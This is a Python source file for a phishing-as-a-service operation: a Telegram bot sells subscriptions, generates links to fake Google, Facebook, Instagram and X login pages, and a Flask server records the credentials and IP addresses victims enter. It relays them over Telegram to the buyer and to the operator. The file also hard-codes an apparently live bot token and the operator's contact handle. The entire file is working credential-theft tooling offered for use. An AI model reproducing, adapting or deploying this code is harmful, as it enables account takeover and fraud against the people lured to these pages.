import os
import sqlite3
import secrets
import threading
import json
import requests
from datetime import datetime, timedelta
from flask import Flask, request, render_template_string

# ==================== CONFIG ====================
BOT_TOKEN = "8641471528:AAE4IB17J6wzBktAmlRR_1vT0dYGne0BoBo"
OWNER_ID = 8530173618
OWNER_USERNAME = "@sexyyboyhere"
BASE_URL = os.environ.get("RENDER_EXTERNAL_URL", "https://twtwqg.onrender.com")

# ==================== DATABASE ====================
conn = sqlite3.connect('data.db', check_same_thread=False)
conn.execute('CREATE TABLE IF NOT EXISTS users(user_id INTEGER PRIMARY KEY,approved INTEGER DEFAULT 0,expiry TEXT,name TEXT,username TEXT)')
conn.execute('CREATE TABLE IF NOT EXISTS pages(pid TEXT PRIMARY KEY,owner INTEGER,template TEXT,url TEXT)')
conn.execute('CREATE TABLE IF NOT EXISTS captured(id INTEGER PRIMARY KEY AUTOINCREMENT,pid TEXT,username TEXT,password TEXT,ip TEXT,timestamp TEXT DEFAULT CURRENT_TIMESTAMP)')
conn.execute('CREATE TABLE IF NOT EXISTS pending(user_id INTEGER PRIMARY KEY,timestamp TEXT)')
conn.commit()

def is_approved(uid):
    r = conn.execute('SELECT approved,expiry FROM users WHERE user_id=?',(uid,)).fetchone()
    if not r or r[0]==0: return False
    if r[1] and datetime.now() > datetime.fromisoformat(r[1]):
        conn.execute('UPDATE users SET approved=0 WHERE user_id=?',(uid,))
        conn.commit()
        return False
    return True

def add_user(uid,name,uname):
    conn.execute('INSERT OR IGNORE INTO users(user_id,name,username) VALUES(?,?,?)',(uid,name,uname))
    conn.execute('UPDATE users SET name=?,username=? WHERE user_id=?',(name,uname,uid))
    conn.commit()

def save_page(pid,owner,tpl,url): conn.execute('INSERT INTO pages VALUES(?,?,?,?)',(pid,owner,tpl,url)); conn.commit()
def save_cap(pid,user,pwd,ip): conn.execute('INSERT INTO captured(pid,username,password,ip) VALUES(?,?,?,?)',(pid,user,pwd,ip)); conn.commit()
def add_pending(uid): conn.execute('INSERT OR REPLACE INTO pending VALUES(?,?)',(uid,datetime.now().isoformat())); conn.commit()
def del_pending(uid): conn.execute('DELETE FROM pending WHERE user_id=?',(uid,)); conn.commit()
def get_pending(): return conn.execute('SELECT user_id,timestamp FROM pending ORDER BY timestamp DESC').fetchall()

def send_msg(chat_id,text):
    requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", json={'chat_id':chat_id,'text':text,'parse_mode':'Markdown'})

def send_photo(chat_id,photo_bytes,caption):
    requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendPhoto", files={'photo':('qr.jpg',photo_bytes)}, data={'chat_id':chat_id,'caption':caption,'parse_mode':'Markdown'})

# ==================== TEMPLATES ====================
TPL = {
    "google": '<!DOCTYPE html><html><head><title>Google Sign In</title><style>body{font-family:Roboto;background:#fff;display:flex;justify-content:center;align-items:center;height:100vh}.card{width:350px;padding:48px 40px;border-radius:8px;box-shadow:0 2px 10px rgba(0,0,0,0.2)}input{width:100%;padding:13px;margin:10px 0;border:1px solid #dadce0;border-radius:4px}button{background:#1a73e8;color:white;padding:12px;width:100%;border:none;border-radius:4px;cursor:pointer}</style></head><body><div class="card"><h2 style="text-align:center">Sign in</h2><form method="POST" action="/login/{{ pid }}"><input type="email" name="email" placeholder="Email" required><input type="password" name="password" placeholder="Password" required><button type="submit">Next</button></form></div></body></html>',
    "facebook": '<!DOCTYPE html><html><head><title>Facebook</title><style>body{background:#f0f2f5;display:flex;justify-content:center;align-items:center;height:100vh}.card{background:white;width:400px;padding:20px;border-radius:8px}input{width:100%;padding:14px;margin:10px 0;border:1px solid #dddfe2;border-radius:6px}button{background:#1877f2;color:white;padding:12px;width:100%;border:none;border-radius:6px;cursor:pointer}</style></head><body><div class="card"><h2 style="color:#1877f2">facebook</h2><form method="POST" action="/login/{{ pid }}"><input type="text" name="email" placeholder="Email or phone" required><input type="password" name="password" placeholder="Password" required><button type="submit">Log In</button></form></div></body></html>',
    "instagram": '<!DOCTYPE html><html><head><title>Instagram</title><style>body{background:#fafafa;display:flex;justify-content:center;align-items:center;height:100vh}.card{background:white;width:350px;padding:40px;border:1px solid #dbdbdb}input{width:100%;padding:9px;margin:6px 0;border:1px solid #dbdbdb;border-radius:3px}button{background:#0095f6;color:white;padding:7px;width:100%;border:none;border-radius:4px;cursor:pointer}</style></head><body><div class="card"><form method="POST" action="/login/{{ pid }}"><input type="text" name="username" placeholder="Phone number, username, or email" required><input type="password" name="password" placeholder="Password" required><button type="submit">Log In</button></form></div></body></html>',
    "twitter": '<!DOCTYPE html><html><head><title>X</title><style>body{background:#000;display:flex;justify-content:center;align-items:center;height:100vh}.card{width:380px;padding:30px}input{width:100%;padding:16px;background:black;border:1px solid #333;border-radius:4px;color:white;margin:10px 0}button{background:white;color:black;padding:12px;width:100%;border-radius:30px;cursor:pointer}</style></head><body><div class="card"><h2 style="color:white">X</h2><form method="POST" action="/login/{{ pid }}"><input type="text" name="username" placeholder="Phone, email, or username" required><input type="password" name="password" placeholder="Password" required><button type="submit">Log in</button></form></div></body></html>'
}

PRICING = """
╔════════════════════════════════════════╗
║     🔥 *PHISHING SERVICE* 🔥           ║
╠════════════════════════════════════════╣
║  🟢 *19 INR* → 2 Days                  ║
║  🟡 *39 INR* → 1 Week                  ║
║  🔴 *99 INR* → Unlimited               ║
╠════════════════════════════════════════╣
║  ⚠️ *FAKE PAYMENTS WILL BE REJECTED*   ║
╠════════════════════════════════════════╣
║  💳 /pay - Get QR code                 ║
║  📞 @sexyyboyhere                      ║
╚════════════════════════════════════════╝
"""

# ==================== PROCESS UPDATES ====================
def process():
    last = 0
    while True:
        try:
            r = requests.get(f"https://api.telegram.org/bot{BOT_TOKEN}/getUpdates", params={'timeout':30,'offset':last+1}).json()
            for u in r.get('result',[]):
                last = u['update_id']
                if 'message' in u:
                    m = u['message']
                    cid = m['chat']['id']
                    uid = m['from']['id']
                    txt = m.get('text','')
                    name = m['from'].get('first_name','')
                    uname = m['from'].get('username','')
                    
                    add_user(uid,name,uname)
                    
                    # ========== OWNER ==========
                    if uid == OWNER_ID:
                        if txt == '/start':
                            send_msg(cid, "👑 *OWNER PANEL*\n\n/approve <id> <days>\n/reject <id>\n/remove <id>\n/pending\n/stats\n/google\n/facebook\n/instagram\n/twitter")
                        elif txt.startswith('/approve'):
                            p = txt.split()
                            if len(p)>=3:
                                conn.execute('INSERT OR REPLACE INTO users(user_id,approved,expiry) VALUES(?,1,?)',(int(p[1]),(datetime.now()+timedelta(days=int(p[2]))).isoformat()))
                                del_pending(int(p[1]))
                                conn.commit()
                                send_msg(cid, f"✅ Approved {p[1]} for {p[2]} days")
                                send_msg(int(p[1]), f"✅ *PAYMENT APPROVED!*\n\nYour subscription is active.\nUse /google, /facebook, /instagram, /twitter")
                        elif txt.startswith('/reject'):
                            p = txt.split()
                            if len(p)>=2:
                                conn.execute('DELETE FROM users WHERE user_id=?',(int(p[1]),))
                                del_pending(int(p[1]))
                                conn.commit()
                                send_msg(cid, f"❌ Rejected {p[1]}")
                                send_msg(int(p[1]), f"❌ *PAYMENT REJECTED!*\nFake payment. Send real payment screenshot.\n📞 @sexyyboyhere")
                        elif txt.startswith('/remove'):
                            p = txt.split()
                            if len(p)>=2:
                                conn.execute('DELETE FROM users WHERE user_id=?',(int(p[1]),)); conn.commit()
                                send_msg(cid, f"✅ Removed {p[1]}")
                        elif txt == '/pending':
                            pend = get_pending()
                            if pend:
                                msg = "📋 *PENDING PAYMENTS:*\n"
                                for uid,ts in pend:
                                    u = conn.execute('SELECT name,username FROM users WHERE user_id=?',(uid,)).fetchone()
                                    msg += f"• {u[0]} | @{u[1]} | ID: `{uid}`\n"
                                send_msg(cid, msg)
                            else:
                                send_msg(cid, "No pending payments")
                        elif txt == '/stats':
                            total = conn.execute('SELECT COUNT(*) FROM users').fetchone()[0]
                            active = conn.execute('SELECT COUNT(*) FROM users WHERE approved=1').fetchone()[0]
                            pend = conn.execute('SELECT COUNT(*) FROM pending').fetchone()[0]
                            send_msg(cid, f"📊 Users:{total} Active:{active} Pending:{pend}")
                        elif txt in ['/google','/facebook','/instagram','/twitter']:
                            tpl = txt.replace('/','')
                            pid = secrets.token_urlsafe(8)
                            url = f"{BASE_URL}/p/{pid}"
                            save_page(pid, uid, tpl, url)
                            send_msg(cid, f"🔗 {tpl.upper()} Link:\n{url}")
                    
                    # ========== APPROVED USER ==========
                    elif is_approved(uid):
                        if txt == '/start':
                            send_msg(cid, "🤖 *PHISHING BOT*\n\n/google\n/facebook\n/instagram\n/twitter\n/mypages\n/captured\n\n📞 @sexyyboyhere")
                        elif txt == '/mypages':
                            pages = conn.execute('SELECT pid,template,url FROM pages WHERE owner=?',(uid,)).fetchall()
                            if pages:
                                msg = "📋 YOUR PAGES:\n"
                                for pid,tpl,url in pages:
                                    msg += f"• {tpl}: {url}\n"
                                send_msg(cid, msg)
                            else:
                                send_msg(cid, "No pages. Use /google etc")
                        elif txt == '/captured':
                            cap = conn.execute('SELECT username,password,ip,timestamp FROM captured WHERE pid IN (SELECT pid FROM pages WHERE owner=?) ORDER BY id DESC LIMIT 10',(uid,)).fetchall()
                            if cap:
                                msg = "📸 CAPTURED:\n"
                                for u,p,ip,ts in cap:
                                    msg += f"• {u} | {p} | {ip}\n"
                                send_msg(cid, msg)
                            else:
                                send_msg(cid, "No data yet")
                        elif txt in ['/google','/facebook','/instagram','/twitter']:
                            tpl = txt.replace('/','')
                            pid = secrets.token_urlsafe(8)
                            url = f"{BASE_URL}/p/{pid}"
                            save_page(pid, uid, tpl, url)
                            send_msg(cid, f"🔗 {tpl.upper()} Link:\n{url}")
                        else:
                            send_msg(cid, "Use /google /facebook /instagram /twitter")
                    
                    # ========== UNAPPROVED USER ==========
                    else:
                        if txt == '/start':
                            send_msg(cid, PRICING)
                        elif txt == '/pay':
                            try:
                                with open('qr.jpg','rb') as f:
                                    send_photo(cid, f.read(), "💳 SCAN QR & PAY\n\nPay 19/39/99 INR\nSend screenshot here\n⚠️ NO FAKE PAYMENTS\n📞 @sexyyboyhere")
                            except:
                                send_msg(cid, "QR not available. Contact @sexyyboyhere")
                        else:
                            send_msg(cid, "Send /start or /pay")
                
                # ========== PAYMENT SCREENSHOT ==========
                if 'message' in u and 'photo' in u['message']:
                    uid = u['message']['from']['id']
                    cid = u['message']['chat']['id']
                    name = u['message']['from'].get('first_name','')
                    uname = u['message']['from'].get('username','')
                    if is_approved(uid):
                        send_msg(cid, "You already have active subscription!")
                        continue
                    fid = u['message']['photo'][-1]['file_id']
                    r = requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/getFile", json={'file_id':fid}).json()
                    fp = r.get('result',{}).get('file_path','')
                    if fp:
                        img = requests.get(f"https://api.telegram.org/file/bot{BOT_TOKEN}/{fp}").content
                        add_pending(uid)
                        send_photo(OWNER_ID, img, f"📸 PAYMENT\nName:{name}\nID:{uid}\n@{uname}\n/approve {uid} <days>\n/reject {uid}")
                        send_msg(cid, "✅ PAYMENT RECEIVED!\nWaiting for approval.\n📞 @sexyyboyhere")
        
        except Exception as e:
            print(e)
        import time
        time.sleep(1)

# ==================== FLASK ====================
app = Flask(__name__)

@app.route('/p/<pid>')
def page(pid):
    r = conn.execute('SELECT template FROM pages WHERE pid=?',(pid,)).fetchone()
    if not r: return "Invalid link"
    return render_template_string(TPL.get(r[0], TPL['google']), pid=pid)

@app.route('/login/<pid>', methods=['POST'])
def login(pid):
    ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    user = request.form.get('email') or request.form.get('username') or ''
    pwd = request.form.get('password') or ''
    save_cap(pid, user, pwd, ip)
    r = conn.execute('SELECT owner FROM pages WHERE pid=?',(pid,)).fetchone()
    if r:
        send_msg(r[0], f"📸 NEW LOGIN!\nUser:{user}\nPass:{pwd}\nIP:{ip}")
        send_msg(OWNER_ID, f"📸 NEW LOGIN!\nUser:{user}\nPass:{pwd}\nIP:{ip}\nPage:{pid}")
    return '<h2>Redirecting...</h2><script>window.location="https://google.com"</script>'

@app.route('/')
def home(): return "Bot running"

def run_flask():
    app.run(host='0.0.0.0', port=int(os.environ.get('PORT',5000)), debug=False, use_reloader=False)

if __name__ == '__main__':
    threading.Thread(target=run_flask, daemon=True).start()
    print("Bot started...")
    process()